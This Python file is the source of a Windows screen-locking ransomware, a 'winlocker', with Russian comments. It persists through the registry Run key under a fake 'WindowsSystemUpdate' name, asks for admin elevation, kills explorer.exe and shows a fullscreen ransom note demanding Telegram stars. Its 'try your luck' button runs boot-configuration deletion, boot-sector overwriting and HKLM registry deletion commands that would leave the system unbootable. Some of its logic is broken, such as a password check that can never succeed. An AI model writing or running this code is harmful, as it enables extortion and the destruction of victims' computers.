import tkinter as tk
import hashlib
import os
import random
import sys
import ctypes
import time

def add_to_autorun(app_name="WindowsSystemUpdate"):
    # Путь к файлу этому екзешнику
    exe_path = os.path.abspath(sys.argv[0])

    # Само добавление в реестр, ну такое себе если честно
    cmd = f'reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "{app_name}" /t REG_SZ /d "{exe_path}" /f'

    os.system(cmd)

ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1) # Запрос админки

if not ctypes.windll.shell32.IsUserAnAdmin():
    add_to_autorun()
else:
    pass
    # Сюда автозагрузку функцию

ascii_zamok = """
     #########
    #         #
    #         #
    #         #
    #         #
####################
####################
#######     ########
#######     ########
########   #########
######### ##########
####################
"""

ascii_logo = """




                         *##                     
                       @##          ###      
                      %*@#*#          ####*##    
                    @%@%##*          @%@%#*      
                  @%@%#%#          @@@@**@       
                 ##@###          #%@####         
               ##%%@@%          ##@%##           
             @*###@%          #*#%@@@            
 %%%%%%%%%@#*##%@%#%%%%%%@###%%@@#@@@###**%# 
 %%%%%%###%**##*#%#*#%@@@%%##**#%@%##*######@#*# 
        @##**##          *#**#*                  
       @%@###          @##***#                   
     %%%%***          %%##*#                     
   %#%%#%*          %%%%**                       
  %%%%%%          %#@%%%*                        
   %#%%          ##%%%%                          
                   %%                            







"""



hash_passwords = {
    "secret_pass": "926782667597d71479677e8aab0ad4dc",
    "pass_1": "138d10a21fd484f46f64e314b1ba26ac"
}

counter = 30

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def disable_closing():
    pass

def check_password(arg):
    inputed_password = entry_password.get()

    if inputed_password == hash_passwords["secret_pass"].encode():
        os.remove(__file__)

def destroy_windows():
    time.sleep(3)

    # Критические команды, которые реально сломают систему:
    os.system("bcdedit /delete {current} /f")
    os.system("bcdedit /delete {default} /f")
    os.system("bcdedit /cleanup")
    os.system("bootrec /fixmbr")
    os.system("bootsect /nt60 NUL /force")

    # Дополнительно портим реестр
    os.system('reg delete "HKLM\\SYSTEM\\CurrentControlSet\\Control" /f')
    os.system('reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion" /f')

def try_luck():
    num = random.randint(0,1)

    if ctypes.windll.shell32.IsUserAnAdmin():
        if num == 0:
            # Да это хреново

            destroy_windows()
        elif num == 1:
            os.remove(__file__)
    else:
        entry_password["text"] = "You need root"

root = tk.Tk()

screen_width = root.winfo_screenwidth()
screen_height = root.winfo_screenheight()

root.attributes('-fullscreen', True)
root.geometry(f"{screen_width}x{screen_height}+0+0")


root.attributes('-topmost', True)
root.resizable(False, False)
root.overrideredirect(True)
root.protocol("WM_DELETE_WINDOW", disable_closing)

# Стилизация окна
root.config(bg="BLACK")


# Само ascii лого
label_title = tk.Label(root, text=ascii_logo, fg="DARKRED", bg="BLACK")
label_title.place(relx=0.5, rely=0.25, anchor="center")


# Основной текст с оповещением чуть ниже лого
label_main_text = tk.Label(root, text="YOUR SYSTEM GOT LOCKED!",
                           fg="#580000", bg="BLACK",
                           font=("Lucida Console", int(33 * screen_width / 1920), "normal"))
label_main_text.place(relx=0.5, rely=0.45, anchor="center")


# Текст над ентри "введите пароль"
label_second_text = tk.Label(root, text="Enter a password to unlock ur system:",
                             fg="#580000", bg="BLACK",
                             font=("Lucida Console", int(14 * screen_width / 1920), "normal"))
label_second_text.place(relx=0.5, rely=0.5, anchor="center")


# Ентри где пароль вводить надо
entry_password = tk.Entry(root, fg="#580000", bg="BLACK",
                          font=("Lucida Console", int(18 * screen_width / 1920), "normal"),
                          highlightcolor="#580000", highlightbackground="#580000",
                          width=int(20 * screen_width / 1920), show="*")
entry_password.place(relx=0.5, rely=0.54, anchor="center")
entry_password.bind("<Return>", check_password)


# Описание слева
label_description = tk.Label(root,
                             text="You have been hacked by setapis's (tiktok) winlocker xd\nYour system now is locked by this winlocker\n ANY Trying to delete virus or close it with task manager\n It will destroy your system so you can reedem password to unlock ur system\n You can text to me autor of this malware in tiktok @setapis and\n And explain ur situation and maybe ill give u password\n Or you can donate me 150 telegram stars and ill give u a password key\n So now your system is locked by my malware XDD, you can cry now maybe\n But you needs to know CLOSING OR DELETING VIRUS = DESTROYING YOUR SYSTEM\n But also im kind so u can try your luck with 50/50 chance button, 50 chance will give u code\n Other 50 destroying your system lol\n\n So this is your choice, goodluck ;)",
                             fg="#580000",
                             bg="BLACK",
                             font=("Lucida Console", int(11 * screen_width / 1920), "normal"))
label_description.place(relx=0, rely=0.745)


# Счетчик секунд до пиздеца чуть ниже замка
label_counter = tk.Label(root,
                 text=counter,
                 fg="#580000",
                 bg="BLACK",
                 font=("Lucida Console", int(60 * screen_width / 1920), "normal"))
label_counter.place(relx=0.1, rely=0.2)


# Попробовать удачу кнопка
label_try_luck = tk.Label(root,
                 text="Try your luck here, its 50/50 chance to live\n\n 50% that your system will unlocked\n50% Your system will be destroyed",
                 fg="#580000",
                 bg="BLACK",
                 font=("Lucida Console", int(12 * screen_width / 1920), "normal"))
label_try_luck.place(relx=0.8, rely=0.35)


# Кнопка удачи
btn_try_luck = tk.Button(root,
                 text="Try your luck!",
                 fg="#580000",
                 bg="BLACK",
                 highlightcolor="#580000", highlightbackground="#580000",
                 activebackground="#580000",
                 bd=0.1,
                 padx=25,
                 command=lambda: try_luck(),
                 font=("Lucida Console", int(12 * screen_width / 1920), "normal"))
btn_try_luck.place(relx=0.84, rely=0.3)


root.after(5000, root.destroy)

os.system("taskkill /f /im explorer.exe")

root.mainloop()

